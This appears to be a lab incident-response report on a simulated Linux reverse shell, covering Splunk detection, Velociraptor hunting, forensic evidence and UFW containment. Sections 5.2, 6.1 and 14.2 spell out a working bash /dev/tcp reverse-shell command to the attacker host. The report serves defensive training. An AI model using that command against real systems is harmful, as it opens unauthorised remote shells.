# Attack 6 — Linux Reverse Shell
## Security Incident Investigation, Threat Detection and DFIR Report

| Report field | Details |
|---|---|
| Project | Linux Attacks — SOC Detection and Response Platform |
| Attack number | 06 |
| Attack name | Linux Reverse Shell |
| Report type | Security Incident Investigation and DFIR |
| Investigation date | 28 November 2026 |
| Timezone | IST (UTC+05:30) |
| Target operating system | Ubuntu Linux ARM64 |
| Attacker operating system | Kali Linux |
| SIEM | Splunk Enterprise |
| Endpoint investigation platform | Velociraptor |
| Report stage | Stage 15 — Final Reporting and Documentation |

---

# 1. Executive Summary

This investigation documents a controlled Linux reverse-shell attack conducted against an Ubuntu Linux endpoint from a Kali Linux attacker machine.

The objective was to demonstrate how an attacker can establish an outbound TCP connection from a compromised Linux endpoint to an attacker-controlled listener and obtain interactive command execution. The exercise also evaluated the endpoint's ability to generate security telemetry, Splunk's ability to identify suspicious activity, Velociraptor's role in endpoint investigation, and the effectiveness of firewall-based containment.

During the original simulation, a reverse-shell connection was successfully established from the Ubuntu target to the Kali listener over TCP port `4444`. The attacker obtained an interactive shell under the dedicated `soc_test` account. The investigation confirmed command execution under that account but did not establish successful privilege escalation to root.

The activity was investigated using Linux authentication logs, auditd telemetry, AppArmor events, endpoint process and network inspection, and Splunk searches. A scheduled Splunk alert named **Linux - Reverse Shell Detection** was confirmed to have triggered.

Following the investigation, the endpoint was contained by applying an outbound UFW rule denying traffic to the known Kali attacker IP address. A subsequent reverse-shell attempt was unsuccessful. The firewall's DROP counter recorded the blocked traffic, while legitimate SSH, Splunk Forwarder and Velociraptor connectivity remained available.

The investigation preserved the collected forensic evidence and recorded SHA-256 hashes for six evidence files.

**Overall result:** The original controlled reverse-shell attack was successfully demonstrated and investigated. The tested outbound connection to the known attacker address was subsequently blocked and post-remediation validation was successful.

# 2. Project Objective

The objective of this attack scenario was to complete the security operations lifecycle for a Linux reverse-shell incident.

The investigation covered:

1. Understanding the reverse-shell technique and its impact.
2. Preparing the Kali attacker and Ubuntu target environments.
3. Executing a controlled reverse-shell simulation.
4. Verifying the resulting endpoint activity.
5. Monitoring the attack telemetry in Splunk.
6. Developing and validating SPL-based detection searches.
7. Configuring and validating a Splunk alert.
8. Conducting endpoint threat hunting using Velociraptor.
9. Performing digital forensics and incident response.
10. Preserving forensic evidence and verifying integrity.
11. Containing the incident and investigating its scope.
12. Applying remediation and security hardening.
13. Validating the effectiveness of the remediation.
14. Integrating the attack into the Linux SOC dashboard.
15. Preparing the final incident report and documentation.

The exercise was performed in the controlled virtual laboratory environment and was limited to the designated attacker and target systems.

# 3. Environment and Architecture

## 3.1 Laboratory infrastructure

| Component | Configuration |
|---|---|
| Attacker machine | Kali Linux |
| Attacker IP address | `192.168.64.6` |
| Target machine | Ubuntu Linux ARM64 |
| Target hostname | `amit-QEMU-Virtual-Machine` |
| Target IP address | `192.168.64.5` |
| Target account | `soc_test` |
| Target account UID | `1003` |
| Network interface | `enp0s1` |
| Reverse-shell destination port | TCP `4444` |
| SIEM platform | Splunk Enterprise |
| Splunk server IP | `192.168.64.1` |
| Splunk receiving port | TCP `9997` |
| Splunk index | `main` |
| Endpoint investigation | Velociraptor |
| Velociraptor server IP | `192.168.64.1` |
| Velociraptor server port | TCP `8002` |

## 3.2 Security telemetry

The investigation used the following telemetry sources:

| Telemetry source | Investigation purpose |
|---|---|
| `/var/log/auth.log` | Authentication, sudo execution and session activity |
| Linux auditd | Process execution, system calls, user activity and security events |
| AppArmor audit events | Mandatory access-control denials |
| UFW / iptables counters | Firewall enforcement and blocked outbound traffic |
| Endpoint process inspection | Shell and process investigation |
| Endpoint network inspection | Active TCP connection investigation |
| Splunk | Centralized security event analysis and detection |
| Velociraptor | Endpoint hunting and forensic investigation |

The relevant Splunk sourcetypes used in the searches included `auth-3` and `linux:audit`.

# 4. Attack Description

## 4.1 What is a reverse shell?

A reverse shell is a remote command-execution technique in which the target endpoint initiates an outbound connection to an attacker-controlled system.

Unlike a traditional remote-access connection where the attacker connects directly to a listening service on the target, a reverse shell causes the target to establish the connection outward.

After the connection is established, the attacker can interact with a shell running on the target through the established communication channel.

Potential security impacts include:

- Unauthorized remote command execution.
- Unauthorized access to local files and system information.
- Execution of reconnaissance commands.
- Further exploitation of local privileges.
- Attempted lateral movement or persistence.
- Communication with an external command-and-control endpoint.

## 4.2 MITRE ATT&CK mapping

| Technique | Technique ID | Relevance |
|---|---|---|
| Command and Scripting Interpreter: Unix Shell | T1059.004 | Bash was used to execute commands through the interactive shell. |
| Non-Application Layer Protocol | T1095 | The reverse-shell communication used a direct TCP connection. |

These mappings describe the observed shell execution and network behavior.

## 4.3 Attack prerequisites

The controlled simulation required:

- A Kali Linux attacker machine.
- An Ubuntu Linux target machine.
- Network connectivity between the two systems.
- A TCP listener on the Kali machine.
- A shell-capable environment on Ubuntu.
- A test account named `soc_test`.
- Relevant authentication and audit telemetry.
- A configured Splunk monitoring pipeline.

# 5. Attack Execution

## 5.1 Attacker preparation

The Kali machine was configured to listen for an incoming TCP connection on port `4444`.

The listener was started at approximately:

**28 November 2026 — 14:34:06 IST**

The listener was used only for the controlled laboratory exercise.

## 5.2 Reverse-shell execution on Ubuntu

The following command was executed on the Ubuntu target:

```bash
/usr/bin/timeout 60s bash -c 'bash -i >& /dev/tcp/192.168.64.6/4444 0>&1'
```

Command details:

| Parameter | Description |
|---|---|
| `/usr/bin/timeout` | Limits the execution duration. |
| `60s` | Original execution timeout. |
| `bash -c` | Executes the supplied shell command. |
| `bash -i` | Starts an interactive Bash shell. |
| `/dev/tcp/192.168.64.6/4444` | Uses Bash TCP redirection to connect to the Kali listener. |
| `0>&1` | Redirects standard input to the connection. |

The command was executed at approximately:

**28 November 2026 — 14:35:06 IST**

## 5.3 Attack result

The Kali listener successfully received an incoming connection from the Ubuntu endpoint.

An interactive shell was established under the following account:

```text
soc_test@amit-QEMU-Virtual-Machine:/home/victim$
```

The following identity commands were executed:

```bash
whoami
id
```

The resulting identity was:

```text
soc_test
```

The account was associated with UID `1003`.

**Attack execution result:** Successful reverse-shell establishment and interactive command execution.

**Privilege escalation result:** No successful root-level privilege escalation was established by the collected evidence.

# 6. Attack Effect Verification

Following execution, the Ubuntu endpoint was inspected to identify the effects of the attack.

The investigation focused on:

- Authentication and sudo activity.
- Process execution.
- Shell activity.
- Active TCP connections.
- Audit events.
- AppArmor enforcement.
- Potential persistence or unauthorized system changes.

## 6.1 Authentication and sudo activity

The authentication journal recorded the opening of a sudo session for `soc_test` at approximately `14:35:06 IST`.

The corresponding command was recorded as:

```text
/usr/bin/timeout 60s bash -c bash -i >& /dev/tcp/192.168.64.6/4444 0>&1
```

The sudo session closed at approximately:

```text
28 November 2026 14:36:06 IST
```

This confirms that the original test session was not continuously active after its recorded closure.

## 6.2 Process investigation

The endpoint was inspected for remaining processes associated with the reverse-shell activity.

The investigation included process inspection using:

```bash
ps -ef | grep -E '[s]oc_test|[b]ash -i|[t]imeout 60'
```

The available evidence did not establish a persistent reverse-shell process after the original session ended.

## 6.3 Network connection investigation

The endpoint was checked for active TCP connections involving port `4444`:

```bash
sudo ss -tnp | grep ':4444' || echo "No active connection on port 4444"
```

Observed result:

```text
No active connection on port 4444
```

The check was performed at approximately `14:37:46 IST`.

## 6.4 AppArmor investigation

The audit records contained an AppArmor denial involving the `hostname` process.

Relevant event details:

| Field | Recorded value |
|---|---|
| Timestamp | `14:36:12.767 IST` |
| Process | `hostname` |
| Executable | `/usr/bin/hostname` |
| PID | `17379` |
| User | `soc_test` |
| AppArmor profile | `hostname` |
| Operation | `sendmsg` |
| Source address | `192.168.64.5` |
| Source port | `46170` |
| Destination address | `192.168.64.6` |
| Destination port | `4444` |
| Result | Denied |
| Error | `EACCES` |

The event demonstrated that AppArmor denied the recorded network-related operation for the `hostname` process.

This denial is an additional security-control observation. It does not mean that AppArmor prevented the original reverse-shell establishment, because the original interactive shell had already been successfully established.

# 7. Splunk Monitoring and Log Analysis

## 7.1 Splunk telemetry

The Ubuntu endpoint forwarded relevant telemetry to Splunk Enterprise.

The investigation used:

| Field | Value |
|---|---|
| Index | `main` |
| Host | `amit-QEMU-Virtual-Machine` |
| Authentication sourcetype | `auth-3` |
| Audit sourcetype | `linux:audit` |
| Target IP | `192.168.64.5` |
| Attacker IP | `192.168.64.6` |
| Destination port | `4444` |

The searches used restricted time windows to correlate events with the current attack exercise rather than unrelated historical activity.

## 7.2 Original reverse-shell activity search

The following SPL search was used to identify the original reverse-shell command in authentication telemetry:

```spl
index=main host="amit-QEMU-Virtual-Machine" sourcetype="auth-3"
earliest="11/28/2026:14:34:30" latest="11/28/2026:14:38:00"
"192.168.64.6" "4444"
| table _time host source sourcetype _raw
| sort _time
```

The search targeted the original attack window and the known attacker address and destination port.

## 7.3 Sudo and session activity search

The following search was used to review authentication and sudo activity associated with the incident:

```spl
index=main host="amit-QEMU-Virtual-Machine" sourcetype="auth-3"
earliest="11/28/2026:14:34:30" latest="11/28/2026:14:38:00"
("sudo" OR "session opened" OR "session closed")
| table _time host source sourcetype _raw
| sort _time
```

This search supported correlation of the reverse-shell command with the account session lifecycle.

## 7.4 Network and AppArmor audit search

The following search was used to review relevant audit telemetry:

```spl
index=main host="amit-QEMU-Virtual-Machine" sourcetype="linux:audit"
earliest="11/28/2026:14:35:00" latest="11/28/2026:14:37:00"
"192.168.64.6" "4444"
| table _time host source sourcetype _raw
| sort _time
```

The investigation identified the AppArmor denial associated with the `hostname` process.

## 7.5 Post-remediation attempt search

A second reverse-shell attempt was recorded after the firewall remediation.

The following SPL search was used:

```spl
index=main host="amit-QEMU-Virtual-Machine" sourcetype="auth-3"
earliest="11/28/2026:15:13:40" latest="11/28/2026:15:14:10"
"192.168.64.6" "4444"
| table _time host source sourcetype _raw
| sort _time
```

The search returned the post-remediation command attempt at approximately:

```text
2026-11-28 15:13:53.411 IST
```

The authentication event establishes that the command was attempted. The firewall DROP counter and failed connectivity test establish the blocking result.

# 8. Splunk Detection and Alert Configuration

## 8.1 Detection objective

The detection objective was to identify suspicious reverse-shell command execution involving:

- Shell execution through Bash.
- A known remote IP address.
- A suspicious destination port.
- Relevant authentication and audit events.
- Activity occurring within the controlled attack time window.

The detection investigation used the `auth-3` and `linux:audit` telemetry sources.

## 8.2 Splunk alert

| Alert property | Recorded configuration |
|---|---|
| Alert name | `Linux - Reverse Shell Detection` |
| Alert type | Scheduled |
| Severity | High |
| Trigger action | Digest |
| Trigger validation | Confirmed |
| Observed trigger time | Approximately `14:44 IST` |

The scheduled alert was confirmed to have triggered following the original attack exercise.

The available investigation record confirms the trigger. It does not independently establish successful email delivery.

## 8.3 Detection limitations

The searches in this investigation use known attack indicators, including the attacker IP and port `4444`.

These indicators are useful for validating this controlled simulation, but a production-quality reverse-shell detection should not depend exclusively on one IP address or port.

Potential detection improvements include correlation of:

- Suspicious shell execution.
- Unusual outbound TCP connections.
- Process ancestry and execution context.
- Shell processes running under unexpected accounts.
- Authentication activity associated with unusual command execution.
- Network connections to uncommon external destinations.

These are recommendations for future detection engineering, not claims that all these conditions were implemented in the current alert.

# 9. Velociraptor Threat Hunting

## 9.1 Investigation objective

Velociraptor was used as the endpoint investigation platform to examine the Ubuntu machine and collect evidence relevant to the reverse-shell incident.

The Velociraptor client was confirmed to be running on the Ubuntu endpoint.

The investigation focused on the following areas:

| Investigation area | Purpose |
|---|---|
| Process activity | Identify shell and related process execution. |
| Account activity | Examine the `soc_test` account and associated activity. |
| Network connections | Identify active or remaining connections involving port `4444`. |
| Authentication | Correlate account and session activity. |
| Persistence | Look for evidence of continuing unauthorized access. |
| Endpoint state | Assess the target after the original attack session. |

## 9.2 Endpoint hunting findings

The endpoint investigation was correlated with the authentication journal, audit records, process inspection and network inspection.

The investigation established:

- The original reverse-shell command was executed under `soc_test`.
- The original interactive shell was successfully established.
- The original sudo session closed.
- No active connection on port `4444` was found during the post-execution check.
- The inspected evidence did not establish a persistent reverse-shell process.

## 9.3 VQL workflow documentation

The project uses VQL for Velociraptor endpoint hunting and forensic collection.

The available Attack 6 evidence records establish the endpoint investigation findings, but do not preserve the complete executed VQL query text or a full exported hunt definition.

For evidence integrity, this report does not invent VQL queries or claim that illustrative queries were executed. The original Velociraptor hunt/export should be retained as the authoritative query record if it is available in the Velociraptor server.

The documented hunting scope and findings above describe the endpoint investigation performed and correlated during this incident.

# 10. Digital Forensics and Incident Investigation

## 10.1 Evidence correlation

The investigation correlated the following evidence sources:

1. Kali listener activity.
2. Ubuntu reverse-shell execution command.
3. Authentication and sudo session records.
4. Linux audit events.
5. AppArmor denial records.
6. Endpoint process inspection.
7. Endpoint network connection inspection.
8. Splunk search results.
9. Post-remediation authentication and firewall evidence.

This correlation allowed the original attack activity to be distinguished from the later post-remediation test.

## 10.2 Scope and impact assessment

| Investigation question | Finding |
|---|---|
| Was the reverse shell established? | Yes. |
| Was interactive command execution obtained? | Yes. |
| Which account was used? | `soc_test`, UID `1003`. |
| Was root-level privilege escalation established? | No. |
| Was an active port `4444` connection found during the later endpoint check? | No. |
| Was a persistent reverse-shell process established by the inspected evidence? | No. |
| Was an AppArmor denial recorded? | Yes, involving `hostname` and `sendmsg`. |
| Was the known attacker destination blocked after remediation? | Yes. |
| Was legitimate management connectivity retained? | Yes, according to the recorded connectivity tests. |

## 10.3 Incident impact

The demonstrated impact was unauthorized interactive command execution under the dedicated `soc_test` account.

The available evidence did not establish:

- Root-level access.
- A persistent reverse-shell process.
- A continuing connection after the original session.
- A confirmed persistence mechanism.
- Confirmed data exfiltration.

These conclusions are limited to the artifacts and time windows examined during this investigation.

# 11. Evidence Preservation and Integrity Verification

The investigation preserved the following evidence files.

## 11.1 Evidence inventory

| Evidence file | Size | SHA-256 |
|---|---:|---|
| `ub6.txt` | 19,094 bytes | `ae3730312b59cd330427e744688f6b12b8296f65f41ec88cccfc7079e9791a94` |
| `AuthenticationLog.csv` | 50,829 bytes | `2812501d54c6b7d9ad512928234c880bde010a7cd58fa4a06659ce6d4cc4fcef` |
| `psl6.csv` | 63,992 bytes | `95a927b18cb0e62990096fc26ca81e5bde43bf757359ad0732ceef7624a5d73a` |
| `Net.csv` | 1,778 bytes | `c10fa38bc8331397273f9c2a635578ccb9c62b72337c501df9760688ad3553ef` |
| `us.csv` | 3,251 bytes | `40f1aa5de8a64dac07c2fd74d324e97e366d2dc77e869f287e97f5833a884f32` |
| `splUb.csv` | 9,262 bytes | `99b329bb99cec85fd2c3008c70d5fb7194ba605951f1a648291e460c1e832323` |

## 11.2 Evidence purpose

| File | Evidence purpose |
|---|---|
| `ub6.txt` | Consolidated Attack 6 execution, endpoint inspection and investigation record. |
| `AuthenticationLog.csv` | Authentication and session telemetry. |
| `psl6.csv` | Process-related evidence. |
| `Net.csv` | Network-related evidence. |
| `us.csv` | User/account-related evidence. |
| `splUb.csv` | Splunk-collected Ubuntu telemetry. |

## 11.3 Integrity considerations

SHA-256 hashes were recorded for the six evidence files to support integrity verification.

The recorded values should be compared against the files retained in the final evidence directory. If any file is modified, regenerated or copied through a process that changes its contents, its hash must be recalculated and the evidence manifest updated.

# 12. Incident Response

## 12.1 Incident identification

The original reverse-shell activity was identified through the correlation of the executed command, authentication activity, audit events and network-related evidence.

The successful interactive shell established that the controlled attack had achieved its intended objective.

## 12.2 Containment

The original session was no longer active during the subsequent endpoint inspection.

The known attacker destination was then restricted using UFW.

The containment objective was to prevent the Ubuntu endpoint from initiating further outbound connections to the known Kali attacker IP.

## 12.3 Eradication

The original reverse-shell command was time-limited. The recorded sudo session closed, and the subsequent process and socket checks did not establish a remaining reverse-shell process or active connection.

The available evidence did not identify a persistence mechanism requiring removal.

The dedicated `soc_test` account was retained rather than unnecessarily deleting or disabling it.

## 12.4 Recovery

After applying the outbound restriction, the required laboratory management connections were checked.

The following services remained reachable:

- Splunk receiver on TCP `9997`.
- Velociraptor server on TCP `8002`.
- SSH access from the Kali machine to the Ubuntu endpoint.

The endpoint therefore retained its required monitoring and administration functionality.

# 13. Remediation and Security Hardening

## 13.1 Root cause

The original attack succeeded because the target endpoint was able to initiate an outbound TCP connection to the attacker-controlled listener, and the shell command successfully used that connection for interactive command execution.

The specific remediation applied in this exercise was to deny outbound traffic to the known attacker IP.

## 13.2 UFW configuration

The Ubuntu firewall was configured with the following policy:

| Firewall setting | Configuration |
|---|---|
| UFW status | Active |
| Default incoming policy | Deny |
| Default outgoing policy | Allow |
| Routed traffic | Disabled |
| SSH from Kali | Allowed |
| SSH from Mac | Allowed |
| Outbound traffic to Kali IP | Denied |

The outbound restriction was applied using:

```bash
sudo ufw deny out to 192.168.64.6
```

The rule specifically restricted outbound traffic to the Kali attacker address.

## 13.3 Firewall enforcement evidence

The following command was used to inspect the UFW output chain:

```bash
sudo iptables -L ufw-user-output -n -v --line-numbers
```

The recorded firewall counter was:

```text
Chain ufw-user-output (1 references)

num  pkts  bytes  target  prot  opt  in  out  source       destination

1    8     480    DROP    all   --   *   *    0.0.0.0/0    192.168.64.6
```

The recorded counter of eight packets and 480 bytes provides evidence that traffic matching the outbound DROP rule was processed.

## 13.4 Additional security recommendations

The following controls are recommended for stronger protection:

- Maintain restrictive outbound network policies where operationally practical.
- Monitor unusual outbound TCP connections.
- Alert on suspicious shell execution and unexpected process ancestry.
- Monitor sudo and privileged command execution.
- Maintain auditd and AppArmor enforcement.
- Review unexpected user sessions and shell processes.
- Retain centralized authentication, audit and endpoint telemetry.
- Periodically test firewall rules against authorized laboratory scenarios.

The applied rule is a targeted restriction for the known attacker IP. It does not prevent all possible reverse-shell connections to arbitrary destinations.

# 14. Post-Remediation Validation

Post-remediation validation was performed to verify that the known attacker destination was blocked while legitimate system functionality remained available.

## 14.1 Outbound connectivity test

The endpoint attempted to connect to the Kali system on TCP port `4444`.

The connection did not succeed and timed out.

## 14.2 Post-remediation reverse-shell attempt

The following command was used for the controlled post-remediation test:

```bash
sudo -u soc_test -- timeout 5s bash -c 'bash -i >& /dev/tcp/192.168.64.6/4444 0>&1'

echo "Exit code: $?"
```

Observed result:

```text
Exit code: 124
```

The timeout exit code indicates that the test command reached its configured timeout. The exit code alone does not establish firewall enforcement; the firewall DROP counter provides the corresponding enforcement evidence.

## 14.3 Splunk verification

The post-remediation command attempt was found in Splunk at approximately:

```text
2026-11-28 15:13:53.411 IST
```

This confirmed that the test attempt was recorded in the centralized telemetry.

## 14.4 Legitimate connectivity validation

The following connectivity checks were successful:

| Connection | Result |
|---|---|
| Ubuntu to Mac Velociraptor server, TCP `8002` | Successful |
| Ubuntu to Mac Splunk receiver, TCP `9997` | Established |
| Kali to Ubuntu SSH | Successful |
| Ubuntu to Kali TCP `4444` after remediation | Blocked / timed out |

## 14.5 Validation summary

| Security control | Validation result |
|---|---|
| Outbound restriction to known attacker IP | Applied |
| Firewall DROP counter | 8 packets / 480 bytes |
| Post-remediation reverse-shell attempt | Unsuccessful |
| Active connection on port `4444` during endpoint check | Not observed |
| Splunk telemetry forwarding | Retained |
| Velociraptor connectivity | Retained |
| SSH administration | Retained |

**Post-remediation result:** The tested connection to the known Kali attacker IP was blocked, and the required management and monitoring connectivity remained functional.

# 15. Splunk SOC Dashboard Integration

The Attack 6 investigation was integrated into the consolidated dashboard:

**Dashboard name:** `Linux SOC - Attack Detection & Response`

The following Attack 6 panels were created:

| Panel | Purpose |
|---|---|
| Attack 6 - Reverse Shell Execution | Displays the original reverse-shell execution evidence. |
| Attack 6 - Post-Remediation Reverse-Shell Attempt | Displays the later attempt after the firewall restriction. |
| Attack 6 - Sudo and Session Activity | Displays sudo execution and session lifecycle events. |
| Attack 6 - Network Connection and AppArmor Denial | Displays relevant audit and network-related security events. |

The dashboard was declared complete at Stage 14.

The dashboard provides a consolidated view of original attack activity, authentication behavior, post-remediation testing and relevant network security events.

# 16. Lessons Learned

The investigation demonstrated several important security operations principles:

1. Reverse shells can use outbound connections, so monitoring only inbound traffic is insufficient.
2. Authentication and audit telemetry can provide useful evidence of shell execution and account activity.
3. Correlating SIEM events with endpoint process and network inspection improves incident confidence.
4. AppArmor can generate useful evidence when a process attempts an operation outside its permitted profile.
5. A targeted outbound firewall restriction can contain communication to a known attacker destination.
6. Post-remediation testing must verify both security enforcement and legitimate service availability.
7. Forensic evidence should be preserved and integrity-checked before final reporting.
8. Detection logic should not rely exclusively on one attacker IP address or one destination port.

# 17. Final Assessment

The Attack 6 reverse-shell scenario completed the controlled attack and investigation lifecycle.

The original attack successfully established an interactive reverse shell under the `soc_test` account. The investigation correlated the attack with authentication and audit telemetry, reviewed endpoint process and network state, and confirmed a scheduled Splunk alert trigger.

The endpoint was subsequently hardened with a targeted UFW outbound restriction. The later attempt to connect to the known Kali attacker address was blocked, with firewall counters providing evidence of enforcement. Required SSH, Splunk and Velociraptor connectivity remained available.

The collected forensic evidence was documented with SHA-256 hashes, and the Attack 6 dashboard panels were integrated into the consolidated Linux SOC dashboard.

**Final technical conclusion:** The original controlled reverse-shell activity was successful. The incident was investigated and contained. The post-remediation attempt to reach the known attacker destination was unsuccessful, and the tested legitimate management and monitoring services remained functional.

---

# 18. Attack 6 Completion Summary

| Lifecycle stage | Description | Recorded status |
|---|---|---|
| Stage 1 | Understand the Attack | Completed |
| Stage 2 | Prepare the Environment | Completed |
| Stage 3 | Execute the Attack | Completed |
| Stage 4 | Verify Attack Effects | Completed |
| Stage 5 | Monitor in Splunk | Completed |
| Stage 6 | Develop and Validate Detection | Completed |
| Stage 7 | Create and Validate Splunk Alerts | Completed |
| Stage 8 | Threat Hunting with Velociraptor | Completed |
| Stage 9 | DFIR Investigation | Completed |
| Stage 10 | Evidence Preservation | Completed |
| Stage 11 | Incident Response | Completed |
| Stage 12 | Remediation and Security Hardening | Completed |
| Stage 13 | Post-Remediation Validation | Completed |
| Stage 14 | Splunk SOC Dashboard | Completed |
| Stage 15 | Final Reporting and Documentation | Report prepared |

**Attack 6 — Linux Reverse Shell: Final incident report prepared.**

**Project methodology:** One attack → complete lifecycle → validation → documentation → next attack.